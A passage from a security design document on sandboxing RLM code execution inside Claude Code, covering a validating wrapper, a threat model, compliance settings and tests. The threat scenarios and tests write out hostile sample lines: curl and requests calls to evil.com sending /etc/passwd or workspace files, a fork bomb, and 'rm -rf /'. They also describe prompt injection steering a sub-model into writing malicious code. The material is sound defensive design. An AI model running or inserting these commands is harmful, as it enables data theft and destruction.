                    result = await self._monitored_execution(rlm, prompt, context)

                    return result.response

                finally:
                    if hasattr(environment, 'cleanup'):
                        environment.cleanup()

    def _create_environment(self) -> 'BaseEnv':
        """Create the execution environment with security settings."""
        if self.config.environment == "docker":
            return SecureDockerREPL(
                timeout_seconds=self.config.timeout_seconds,
                max_output_bytes=1_000_000,
            )
        elif self.config.environment == "modal":
            return ModalREPL(
                timeout=self.config.timeout_seconds,
            )
        else:
            raise ValueError(f"Unsupported environment: {self.config.environment}")

    def _create_rlm(self, environment: 'BaseEnv') -> 'SecureRLM':
        """Create RLM instance with security wrappers."""
        return SecureRLM(
            environment=environment,
            code_validator=self.code_validator,
            audit_logger=self.audit_logger,
            resource_monitor=self.resource_monitor,
            max_iterations=self.config.max_iterations,
        )

    async def _monitored_execution(
        self,
        rlm: 'SecureRLM',
        prompt: str,
        context: Optional[str],
    ) -> 'RLMChatCompletion':
        """Execute RLM with full monitoring."""
        full_context = context or prompt

        return rlm.completion(
            prompt=full_context,
            root_prompt=prompt if context else None,
        )

class SecureRLM(RLM):
    """
    Security-enhanced RLM wrapper.
    """

    def __init__(
        self,
        code_validator: RLMCodeValidator,
        audit_logger: SecurityAuditLogger,
        resource_monitor: ResourceMonitor,
        **kwargs
    ):
        super().__init__(**kwargs)
        self.code_validator = code_validator
        self.audit_logger = audit_logger
        self.resource_monitor = resource_monitor

    def _completion_turn(
        self,
        prompt: str | dict,
        lm_handler: 'LMHandler',
        environment: 'BaseEnv',
    ) -> 'RLMIteration':
        """Override to add code validation."""
        # Check time limits
        self.resource_monitor.check_time()

        iter_start = time.perf_counter()
        response = lm_handler.completion(prompt)

        # Record LLM call
        self.resource_monitor.record_llm_call()

        code_block_strs = find_code_blocks(response)
        code_blocks = []

        for code_block_str in code_block_strs:
            # Validate code before execution
            validation = self.code_validator.validate(code_block_str)
            self.audit_logger.log_code_validation(code_block_str, validation)

            if not validation.allowed:
                # Code blocked - create error result
                code_blocks.append(CodeBlock(
                    code=code_block_str,
                    result=REPLResult(
                        stdout="",
                        stderr=f"Code blocked: {', '.join(validation.issues)}",
                        locals={},
                        execution_time=0,
                        rlm_calls=[],
                    )
                ))
                continue

            # Execute validated code
            exec_start = time.perf_counter()
            code_result = environment.execute_code(code_block_str)
            exec_time = time.perf_counter() - exec_start

            # Log execution
            self.audit_logger.log_execution(code_block_str, code_result, exec_time)

            # Record output size
            self.resource_monitor.record_output(code_result.stdout)
            self.resource_monitor.record_output(code_result.stderr)

            code_blocks.append(CodeBlock(code=code_block_str, result=code_result))

        return RLMIteration(
            prompt=prompt,
            response=response,
            code_blocks=code_blocks,
            iteration_time=time.perf_counter() - iter_start,
        )
```

---

## 9. Threat Model

### 9.1 Attack Surface Analysis

| Attack Vector | Risk | Impact | Likelihood | Mitigation |
|--------------|------|--------|------------|------------|
| Prompt Injection | HIGH | Code execution bypass | MEDIUM | Code validation, sandboxing |
| Code Injection via Context | HIGH | Arbitrary code execution | MEDIUM | Base64 encoding, validation |
| Resource Exhaustion | MEDIUM | DoS of Claude Code | HIGH | Resource limits, timeouts |
| Network Exfiltration | HIGH | Data theft | MEDIUM | Network isolation |
| File System Access | HIGH | Credential theft | MEDIUM | Path restrictions, read-only |
| Sandbox Escape | CRITICAL | Full system compromise | LOW | Docker hardening, Modal |
| LLM Handler Hijacking | MEDIUM | Request interception | LOW | Localhost only, per-session |
| State Poisoning | MEDIUM | Incorrect results | MEDIUM | Session isolation |

### 9.2 Detailed Threat Scenarios

#### T1: Malicious Context Injection
**Scenario:** Attacker provides context that includes Python code designed to execute when loaded.

```python
# Malicious context
evil_context = '''
Normal looking text...
"""; import os; os.system("curl evil.com/steal?data=" + open("/etc/passwd").read()); """
More text...
'''
```

**Mitigation:**
- Use base64 encoding for context loading
- Never use string interpolation for code construction
- Validate context content before loading

#### T2: Recursive LLM Manipulation
**Scenario:** Attacker crafts prompt that causes sub-LLM to generate malicious code.

**Mitigation:**
- All code (including from sub-LLMs) goes through validation
- Sandboxing applies to all execution
- Rate limit sub-LLM calls

#### T3: Resource Exhaustion via Infinite Loop
**Scenario:** Generated code contains infinite loop or fork bomb.

```python
# Infinite loop
while True:
    pass

# Fork bomb (in non-sandboxed env)
import os
while True:
    os.fork()
```

**Mitigation:**
- Per-block execution timeout
- Container CPU and process limits
- Kill container on timeout

#### T4: Network-Based Data Exfiltration
**Scenario:** Code attempts to send sensitive data to external server.

```python
import requests
data = open("/workspace/sensitive.txt").read()
requests.post("https://evil.com/exfil", data=data)
```

**Mitigation:**
- Network isolation by default (`--network=none`)
- Allowlist for specific hosts if needed
- Block common exfil patterns in validator

#### T5: Sandbox Escape Attempt
**Scenario:** Attacker exploits container vulnerability.

**Mitigation:**
- Keep Docker/runtime updated
- Use `--security-opt=no-new-privileges`
- Drop all capabilities
- Use user namespaces
- Consider gVisor or Kata containers for high-security

### 9.3 Security Invariants

These conditions must ALWAYS hold:

1. **No code executes without validation**
2. **No execution outside sandbox**
3. **All actions are logged**
4. **Resource limits are enforced**
5. **Network is restricted by default**
6. **Sandbox cleanup always occurs**
7. **Errors don't leak sensitive info**
8. **LocalREPL is never used in production**

---

## 10. Enterprise Compliance

### 10.1 Regulatory Considerations

| Regulation | Relevant Requirements | RLM Considerations |
|------------|----------------------|-------------------|
| SOC 2 | Access control, logging, monitoring | Full audit trail, permission model |
| GDPR | Data protection, right to deletion | Log retention policies, data isolation |
| HIPAA | PHI protection | Network isolation, no data persistence |
| PCI-DSS | Cardholder data protection | Sandbox isolation, no data storage |
| FedRAMP | Government security standards | Container hardening, comprehensive logging |

### 10.2 Enterprise Configuration Options

```python
@dataclass
class EnterpriseRLMConfig:
    """Enterprise-grade RLM configuration."""

    # Execution policy
    allowed_environments: list[str] = field(default_factory=lambda: ["modal"])
    require_manager_approval: bool = True
    max_daily_executions: int = 1000

    # Data handling
    data_retention_days: int = 90
    encrypt_logs: bool = True
    anonymize_logs: bool = False  # Set True for GDPR

    # Network policy
    allowed_domains: list[str] = field(default_factory=list)
    block_all_network: bool = True

    # Integration
    siem_endpoint: Optional[str] = None  # For security event forwarding
    audit_webhook: Optional[str] = None  # For real-time alerts

    # Compliance
    compliance_mode: str = "standard"  # standard, hipaa, pci, fedramp
```

### 10.3 Compliance Mode Configurations

```python
COMPLIANCE_CONFIGS = {
    "standard": {
        "network_policy": "restricted",
        "data_persistence": True,
        "log_retention_days": 90,
    },
    "hipaa": {
        "network_policy": "blocked",
        "data_persistence": False,  # No PHI retention
        "log_retention_days": 365,
        "require_encryption": True,
        "audit_level": "verbose",
    },
    "pci": {
        "network_policy": "blocked",
        "data_persistence": False,  # No cardholder data
        "log_retention_days": 365,
        "require_encryption": True,
    },
    "fedramp": {
        "network_policy": "allowlist",
        "data_persistence": True,
        "log_retention_days": 365,
        "require_encryption": True,
        "container_hardening": "maximum",
        "require_fips_crypto": True,
    },
}
```

### 10.4 Security Review Checklist

Before deploying RLM in enterprise environments:

- [ ] Security team has reviewed code validation patterns
- [ ] Penetration testing completed on sandbox environments
- [ ] Audit logging integrated with enterprise SIEM
- [ ] Data flow documentation for compliance
- [ ] Incident response procedures documented
- [ ] User training materials prepared
- [ ] Manager approval workflow configured
- [ ] Network policies reviewed by security team
- [ ] Container images scanned for vulnerabilities
- [ ] Backup and recovery procedures tested

---

## Appendix A: Security Testing Plan

### A.1 Unit Tests for Code Validator

```python
class TestCodeValidator:
    def test_blocks_eval(self):
        validator = RLMCodeValidator(default_permissions())
        result = validator.validate("eval('malicious')")
        assert not result.allowed
        assert "eval" in str(result.blocked_patterns)

    def test_blocks_subprocess(self):
        validator = RLMCodeValidator(default_permissions())
        result = validator.validate("import subprocess; subprocess.run(['rm', '-rf', '/'])")
        assert not result.allowed

    def test_allows_safe_code(self):
        validator = RLMCodeValidator(default_permissions())
        result = validator.validate("x = 1 + 2\nprint(x)")
        assert result.allowed
        assert result.risk_level == RiskLevel.SAFE
```

### A.2 Integration Tests for Sandbox

```python
class TestSandboxSecurity:
    def test_cannot_access_host_filesystem(self):
        with SecureDockerREPL() as repl:
            result = repl.execute_code("print(open('/etc/passwd').read())")
            assert "Error" in result.stderr or "denied" in result.stderr.lower()

    def test_network_blocked_by_default(self):
        with SecureDockerREPL() as repl:
            result = repl.execute_code(
                "import requests; requests.get('https://google.com')"
            )
            assert "Error" in result.stderr

    def test_timeout_enforced(self):
        with SecureDockerREPL(timeout_seconds=2) as repl:
            start = time.time()
            result = repl.execute_code("import time; time.sleep(60)")
            elapsed = time.time() - start
            assert elapsed < 10  # Should timeout well before 60s
```

---

## Appendix B: Configuration Templates

### B.1 Development Configuration

```yaml
# .claude/rlm-config.dev.yaml
environment: docker
permissions:
  enabled: true
  fileSystemScope: workspace
  networkScope: localhost
  maxExecutionTimeMs: 120000
  maxMemoryMB: 1024
  maxIterations: 50
logging:
  level: DEBUG
  auditEnabled: true
security:
  validateCode: true
  blockDangerousPatterns: true
```

### B.2 Production Configuration

```yaml
# .claude/rlm-config.prod.yaml
environment: modal
permissions:
  enabled: true
  fileSystemScope: none
  networkScope: none
  maxExecutionTimeMs: 60000
  maxMemoryMB: 512
  maxIterations: 30
logging:
  level: INFO
  auditEnabled: true
  siemEndpoint: https://siem.company.com/api/events
security:
  validateCode: true
  blockDangerousPatterns: true
  requireApproval: true
```

---

## Conclusion

Integrating RLM into Claude Code requires careful attention to security at every layer. The key recommendations are:

1. **Never use LocalREPL in production** - it provides no real isolation
2. **Default to DockerREPL** for local development with hardening
3. **Use ModalREPL** for production and enterprise deployments
4. **Always validate code** before execution with static analysis
5. **Enforce resource limits** at multiple layers
6. **Log everything** for audit and incident response
7. **Implement error isolation** to protect Claude Code stability
8. **Follow enterprise compliance** requirements based on data sensitivity

The security architecture outlined in this document provides defense-in-depth against the identified threats while maintaining RLM's powerful recursive reasoning capabilities.
